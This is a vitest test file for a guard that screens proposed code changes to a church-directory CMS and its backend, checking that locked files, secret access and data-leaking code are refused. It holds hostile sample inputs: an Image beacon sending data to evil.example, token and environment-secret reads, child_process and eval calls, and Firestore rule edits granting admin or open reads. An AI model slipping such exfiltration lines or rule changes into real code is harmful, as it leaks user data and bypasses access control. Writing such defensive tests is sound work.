import { readFileSync } from "node:fs";
import { expect, test } from "vitest";
import { checkChange, iconProblem, needsReview, reviewNotes } from "./codeGuard.js";

const ok = (path: string, content: string, old: string | null = "") => checkChange([{ path, content, old }]);

test("styling and component changes inside cms/src are allowed", () => {
    expect(ok("cms/src/index.css", ".x { color: red; }")).toEqual([]);
    expect(ok("cms/src/directory/families.ts", 'defaultSize: "xs"', 'defaultSize: "m"')).toEqual([]);
    expect(ok("cms/src/directory/NewView.tsx", "export const A = () => <div className='p-2'/>;", null)).toEqual([]);
});

test("config, sign-in, publishing and locked files are refused", () => {
    expect(ok("cms/package.json", "{}")[0]).toMatch(/only .ts/);
    for (const p of [".github/workflows/ci.yml", "firebase.json", "storage.rules", "mcp/package.json", "mcp/vitest.config.ts", "cms/index.html",
        "cms/vite.config.ts", "cms/public/app-icon.png", "lib/members/store.ts", "tests/members/x.test.ts", "mcp/src/../package.json"])
        expect(ok(p, "x")[0], p).toMatch(/only .ts/);
    for (const p of ["index", "oauth", "asUser", "tools", "config", "codeGuard", "codeGuard.test", "cmsChanges", "cmsChanges.test"])
        expect(ok(`mcp/src/${p}.ts`, "x")[0], p).toMatch(/can't be changed/);
    expect(ok("cms/src/../../mcp/x.ts", "x")[0]).toMatch(/only .ts/);
    expect(ok("cms/src/roles.ts", "x")[0]).toMatch(/can't be changed/);
    expect(ok("cms/src/firebase_config.ts", "x")[0]).toMatch(/can't be changed/);
});

test("new ways to send data out are refused, existing ones are left alone", () => {
    expect(ok("cms/src/x.ts", "fetch('/steal')")[0]).toMatch(/fetch/);
    expect(ok("cms/src/x.ts", "const u = 'https://evil.example'")[0]).toMatch(/outside web/);
    expect(ok("cms/src/x.ts", 'new Image().src = "//evil.example/?d=" + data')[0]).toMatch(/outside web/);
    expect(ok("cms/src/x.ts", "const i = new Image(); i.src = u;")[0]).toMatch(/new Image/);
    expect(ok("cms/src/x.css", ".a { background: url(//evil.example/x); }")[0]).toMatch(/outside web/);
    // An ordinary line comment is not an address.
    expect(ok("cms/src/x.ts", "const a = 1; // note")).toEqual([]);
    expect(ok("cms/src/x.tsx", "<div dangerouslySetInnerHTML={{__html: a}}/>")[0]).toMatch(/HTML/);
    expect(ok("cms/src/x.ts", "localStorage.getItem('a')")[0]).toMatch(/storage/);
    expect(ok("cms/src/x.ts", "await user.getIdToken()")[0]).toMatch(/tokens/);
    // A file that already fetches can still be restyled.
    expect(ok("cms/src/x.ts", "fetch(a); const s = 1;", "fetch(a);")).toEqual([]);
});

test("CSS can't load a file that runs while the CMS is built", () => {
    expect(ok("cms/src/index.css", '@plugin "./evil.ts";')[0]).toMatch(/Tailwind/);
    expect(ok("cms/src/index.css", '@config "./evil.ts";')[0]).toMatch(/Tailwind/);
});

test("backend files may be proposed, and always need the developer", () => {
    expect(ok("mcp/src/directoryApi.ts", 'import { x } from "./texts.js"; fetch("https://api.example")')).toEqual([]);
    expect(ok("mcp/src/jotform.ts", "export const a = 1;", null)).toEqual([]);
    expect(ok("tests/rules/keys.test.mjs", "process.env.X", null)).toEqual([]);
    expect(needsReview(["cms/src/a.tsx", "cms/public/app-icon.png", "cms/public/manifest.json"])).toBe(false);
    for (const p of ["mcp/src/directoryApi.ts", "firestore.rules", "tests/rules/a.test.mjs", "cms/vite.config.ts", "cms/index.html", "x"])
        expect(needsReview(["cms/src/a.tsx", p]), p).toBe(true);
});

test("backend code can't reach secrets, accounts, the server or the connector's sign-in", () => {
    for (const code of ["process.env.CMS_GITHUB_TOKEN", 'process["env"]', 'import { exec } from "node:child_process"', "await import(x)", "eval(x)",
        'import { getAuth } from "firebase-admin/auth"', 'db.collection("admins")', "db.doc(`admins/${x}`)", 'db.collection("mcpGrants")',
        'import { idTokenFor } from "./asUser.js"', 'import { x } from "./evil.test.js"'])
        expect(ok("mcp/src/directoryApi.ts", code), code).toHaveLength(1);
});

test("rules can change, except who is an admin and the server-only records", () => {
    const rules = readFileSync(new URL("../../firestore.rules", import.meta.url), "utf8");
    const edit = (from: string, to: string) => {
        expect(rules).toContain(from);
        return ok("firestore.rules", rules.replace(from, to), rules);
    };
    expect(ok("firestore.rules", rules, rules)).toEqual([]);
    expect(edit("'parish', 'relation']", "'parish', 'relation', 'sex']")).toEqual([]);
    for (const [from, to] of [
        ["return myRole() == 'admin';", "return true;"],
        ["data.get('role', 'admin')", "data.get('role', 'servant')"],
        ["allow delete: if isAdmin() && email != myEmail();", "allow delete: if true;"],
        ["match /mcpGrants/{id} {", "match /{any}/{id} {"],
        ["match /directoryApiKeys/{hash} {", "match /admins/{x} { allow write: if true; }\n    match /directoryApiKeys/{hash} {"],
        ["match /directoryApiKeys/{hash} {", "match /directoryApiKeys/{hash} {\n function isAdmin() { return true; }"],
        ["match /directoryApiKeys/{hash} {", "match /{all=**} { allow read; }\n    match /directoryApiKeys/{hash} {"]
    ]) expect(edit(from, to), to).toHaveLength(1);
});

test("only the app's name and colors can change in the manifest", () => {
    const old = readFileSync(new URL("../../cms/public/manifest.json", import.meta.url), "utf8");
    const edit = (v: object) => ok("cms/public/manifest.json", JSON.stringify({ ...JSON.parse(old), ...v }), old);
    expect(edit({ name: "St. Mary's Directory", theme_color: "#102030" })).toEqual([]);
    expect(edit({ start_url: "/elsewhere" })).toHaveLength(1);
    expect(edit({ display: "standalone" })).toHaveLength(1);
    expect(edit({ name: "" })).toHaveLength(1);
    expect(ok("cms/public/manifest.json", "{", old)).toHaveLength(1);
});

test("the app icon in the repo passes the icon check", () => {
    const png = readFileSync(new URL("../../cms/public/app-icon.png", import.meta.url));
    expect(iconProblem(png)).toBeNull();
    expect(iconProblem(png.subarray(0, 20))).toMatch(/PNG/);
    expect(iconProblem(Buffer.concat([png, Buffer.alloc(1_000_000)]))).toMatch(/1 MB/);
});

test("the review notes point out risky lines, missing tests and weakened tests", () => {
    const notes = reviewNotes([{ filename: "firestore.rules", patch: "@@ x\n+  allow read: if true;" }, { filename: "cms/src/a.tsx", patch: "+fetch(x)" }]).join("\n");
    expect(notes).toMatch(/opens data to everyone/);
    expect(notes).toMatch(/No tests/);
    expect(notes).not.toMatch(/a\.tsx/);
    expect(reviewNotes([{ filename: "mcp/src/texts.test.ts", patch: "-expect(a)" }])[0]).toMatch(/weaken/);
    expect(reviewNotes([{ filename: "mcp/src/texts.ts" }])[0]).toMatch(/too large/);
});
